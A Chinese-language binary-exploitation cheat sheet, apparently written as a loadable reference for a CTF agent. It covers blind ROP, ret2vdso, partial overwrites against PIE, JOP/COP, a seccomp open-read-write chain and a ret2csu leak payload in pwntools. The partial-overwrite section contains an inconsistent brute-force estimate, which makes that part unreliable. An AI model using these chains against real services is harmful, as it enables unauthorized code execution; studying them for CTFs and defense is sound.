# 进阶 ROP 技术 — BROP、部分覆写、JOP、COP

> **加载判据**：当你需要盲 ROP 方法论、用于绕过 ASLR 的 ret2vdso、用于绕过 PIE 的部分覆写，或替代性的代码复用范式（JOP/COP）时，加载本文。
## 1. 盲 ROP（BROP）

在**拿不到二进制**的情况下利用远程栈溢出。要求服务是 fork 型的（canary 与 ASLR 布局在多次崩溃之间保持不变）。

### BROP 攻击阶段

| 阶段 | 目标 | 方法 |
|---|---|---|
| 1. 栈读取 | 确定缓冲区偏移 + canary | 逐字节暴力枚举（子进程崩溃 = 字节错误） |
| 2. 找 stop gadget | 一个不会崩溃的地址 | 在代码段中扫描能 `ret` 到有效代码的地址（例如死循环、`sleep`） |
| 3. 找 BROP gadget | `__libc_csu_init` gadget | 扫描 6 次 pop 的模式：探测某地址，若在 6 次 pop + ret 之后崩溃 → 就是 BROP gadget |
| 4. 找 puts/write 的 PLT | 用于泄漏内存的函数 | 探测 PLT 表项：把 RDI 设为已知可读地址，调用候选函数，检查是否有输出 |
| 5. 导出二进制 | 泄漏 .text、.got、.dynamic | 用 puts(addr) 逐页从内存读出二进制 |
| 6. 标准 ROP | 用导出的二进制构造利用 | 对导出文件跑 ROPgadget，再做 ret2libc |

### BROP gadget 识别

`__libc_csu_init` 的尾部会 pop 6 个寄存器然后返回。探测布局：

```
[overflow][canary][saved_rbp][candidate_addr][A][A][A][A][A][A][stop_gadget]
                                              rbx rbp r12 r13 r14 r15
```

若进程存活（走到了 stop gadget）→ 该候选是 6-pop gadget（大概率就是 BROP gadget）。

### Trap gadget 与 Stop gadget

- **Stop gadget**：让进程挂起或可预测地响应（而不是崩溃）的地址
- **Trap gadget**：会导致崩溃的地址（0x0、未映射页）— 用作探测的终止符

### PLT 识别

PLT 表项按 16 字节等距排列。探测：把 RDI 设为一个已知可读地址，遍历 PLT 基址 + N*16，检查 socket 上是否出现输出 → 即找到 puts/write。
## 2. ret2vdso（32 位 ASLR 绕过）

vDSO（virtual Dynamic Shared Object）是内核映射的一页，内含优化的系统调用桩。在**32 位 Linux 内核 < 3.18** 上，vDSO 被映射在**固定地址**或熵很低的位置。

### 攻击方法

1. 在 vDSO 中定位 `sigreturn` gadget（地址固定或可暴力枚举）
2. 借 vDSO 的 sigreturn 走 SROP，设置全部寄存器
3. 通过系统调用执行 `execve("/bin/sh", 0, 0)`

| 内核版本 | vDSO ASLR | 熵 |
|---|---|---|
| < 2.6.18（32 位） | 固定于 0xffffe000 | 无 |
| 2.6.18–3.17（32 位） | 1 页随机化 | 约 8 比特（256 个位置） |
| ≥ 3.18（32 位） | 完整 ASLR | 与 mmap 相同 |
| 64 位 | 始终随机化 | 完整 ASLR |

**现代相关性**：仅限于遗留的 32 位系统。64 位上 vDSO 已完全随机化。
## 3. 部分覆写（绕过 PIE）

开启 PIE 后代码基址被随机化，但**最低 12 位**（页内偏移）始终固定。只覆写返回地址的最低 1–2 个字节，就能把执行流重定向到同一页或邻近页面内。

### 技术要点

```
原始返回地址：0x5555555551??（最低 12 位 = 0x1??，固定）
覆写最低 2 字节：0x555555551234 → 重定向到二进制内偏移 0x1234

若只覆写最低 1 字节（无 null 字节问题）：
  只有 4 比特未知（半字节暴力 = 16 次尝试）
若覆写最低 2 字节：
  只有 4 比特未知（页对齐）= 16 次尝试
```

### 适用场景

| 场景 | 技术 |
|---|---|
| PIE + 无信息泄漏 | 部分覆写返回地址的低位字节 |
| PIE + 一字节溢出 | 覆写保存的 RBP 低字节 → 栈帧错位 → 二次泄漏 |
| PIE + 格式化字符串 | 先泄漏完整 PIE 基址（优于部分覆写） |

### 实战注意

- 地址中的 null 字节：64 位地址的高位通常含 `\x00`，因此基于溢出的覆写会自然写入 null 终止符
- 成功率：部分覆写的成功取决于未知的半字节（每次 1/16）
- 若进程以相同布局重启，可结合 fork 做暴力枚举
## 4. JOP — 跳转导向编程

用间接 `jmp` 指令替代 `ret` 的 ROP 变体。

### Dispatcher gadget 模式

```nasm
; Dispatcher：推进"虚拟 PC"表并跳到下一个 gadget
add rax, 8       ; 推进表指针
jmp [rax]        ; 跳到下一个功能 gadget
```

每个功能 gadget 都以 `jmp [rax]`（或等价指令）结尾，以回到 dispatcher。

### JOP gadget 类型

| 类型 | 示例 | 用途 |
|---|---|---|
| Dispatcher | `add rax, 8; jmp [rax]` | 控制执行序列 |
| 功能型 | `pop rdi; jmp [rax]` | 设置寄存器 |
| 初始化型 | 把 RAX 设为 dispatch 表地址 | 引导启动 |

### JOP 的意义

- **CET/影子栈**：Intel CET 用影子栈校验 `ret` — ROP 的返回会被拦下，但 `jmp` gadget 不受影子栈检查（不过 IBT 可能限制间接跳转）
- 有些二进制里 `jmp` gadget 很多，`ret` gadget 很少
## 5. COP — 调用导向编程

使用间接 `call` 指令。每个 gadget 以 `call [reg]` 结尾，以串联到下一个。

```nasm
; COP gadget 示例
mov rdi, rbx
call [rax + 0x10]   ; 通过函数指针表串联到下一个 gadget
```

### COP vs ROP vs JOP 对比

| 维度 | ROP | JOP | COP |
|---|---|---|---|
| 串联机制 | `ret` | `jmp [reg]` | `call [reg]` |
| 栈消耗 | 有（RSP 前进） | 无（基于表） | 有（压入返回地址） |
| CET 影子栈 | 被阻断 | 不被直接阻断 | 部分被阻断（IBT） |
| gadget 可得性 | 最常见 | 中等 | 最少 |
| 复杂度 | 低 | 高（需要 dispatcher） | 高 |
## 6. 基于栈的 ORW（open-read-write）

当 `execve` 被 seccomp 禁用，但 `open`/`read`/`write` 仍允许时，构造 ROP 链读取 flag 文件。

### x86-64 上 ORW 的系统调用号

| 系统调用 | 编号 | 参数 |
|---|---|---|
| `open`（或 `openat`） | 2（257） | RDI=路径, RSI=flags, RDX=mode |
| `read` | 0 | RDI=fd, RSI=buf, RDX=count |
| `write` | 1 | RDI=fd(1), RSI=buf, RDX=count |

```python
# ORW ROP 链骨架
rop = b""
# open("flag", O_RDONLY)
rop += p64(pop_rdi) + p64(flag_str_addr)
rop += p64(pop_rsi_r15) + p64(0) + p64(0)
rop += p64(pop_rax) + p64(2) + p64(syscall_ret)
# read(fd=3, buf, 0x100)
rop += p64(pop_rdi) + p64(3)
rop += p64(pop_rsi_r15) + p64(buf_addr) + p64(0)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(0) + p64(syscall_ret)
# write(1, buf, 0x100)
rop += p64(pop_rdi) + p64(1)
rop += p64(pop_rsi_r15) + p64(buf_addr) + p64(0)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(1) + p64(syscall_ret)
```## 7. ret2csu 扩展模式

### 变体：用 csu_init 对 GOT 做间接调用

```python
csu_pop = elf_base + 0x40123A  # pop rbx..r15; ret
csu_call = elf_base + 0x401220  # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]

payload = b"A" * offset
payload += p64(csu_pop)
payload += p64(0)  # rbx = 0
payload += p64(1)  # rbp = 1（跳过循环）
payload += p64(elf.got["write"])  # r12 → call *GOT[write]
payload += p64(8)  # r13 → rdx = 8（计数）
payload += p64(elf.got["puts"])  # r14 → rsi = GOT[puts]（泄漏）
payload += p64(1)  # r15 → edi = 1（stdout）
payload += p64(csu_call)
payload += b"A" * 56  # 为调用后的 7 次 pop 做填充
payload += p64(main_addr)  # 返回 main
```

### ret2csu 失效的情形

- **开启 PIE**：csu gadget 地址未知（需先泄漏）
- **静态二进制**：可能不存在 `__libc_csu_init` → 退回 SROP
- **只能设置 `edi`**：r15d → edi（32 位零扩展），无法设置完整 64 位 RDI → 如有可用的 `pop rdi` 则配合使用
## 8. 架构相关说明

### ARM ROP

| 维度 | ARM32 | AArch64 |
|---|---|---|
| 返回寄存器 | LR (R14) | LR (X30) |
| 关键 gadget | `pop {r0-r3, pc}` | `ldp x29, x30, [sp]; ret` |
| 系统调用 | `svc #0` | `svc #0` |
| NOP sled | `mov r0, r0`（0xe1a00000） | `nop`（0xd503201f） |
| Thumb 模式 | 混合 ARM/Thumb gadget | 不适用（仅 A64） |

### MIPS ROP

- 默认无 NX（许多 MIPS 设备栈可执行）→ shellcode 往往可行
- 分支延迟槽：分支之后的指令总会被执行
- gadget：`jalr $t9`，参数用 `$a0`–`$a3`
- 缓存一致性：写操作与执行之间可能需要 `sleep(1)` 等待 I-cache 刷新
## 9. 工具链速查

```bash
# 查找特定 gadget
ROPgadget --binary ./pwn --only "pop|ret" | grep rdi
ropper -f ./pwn --search "pop rdi; ret"

# 自动生成链
ROPgadget --binary ./pwn --ropchain

# 查看 one_gadget 的约束
one_gadget ./libc.so.6 -l 2  # level 2 = 结果更多、约束更宽松

# 在 GDB 中验证 gadget
gdb ./pwn -ex "x/3i 0x401234"

# pwntools 模板
pwn template --host remote.ctf --port 1337 ./pwn > exploit.py
```
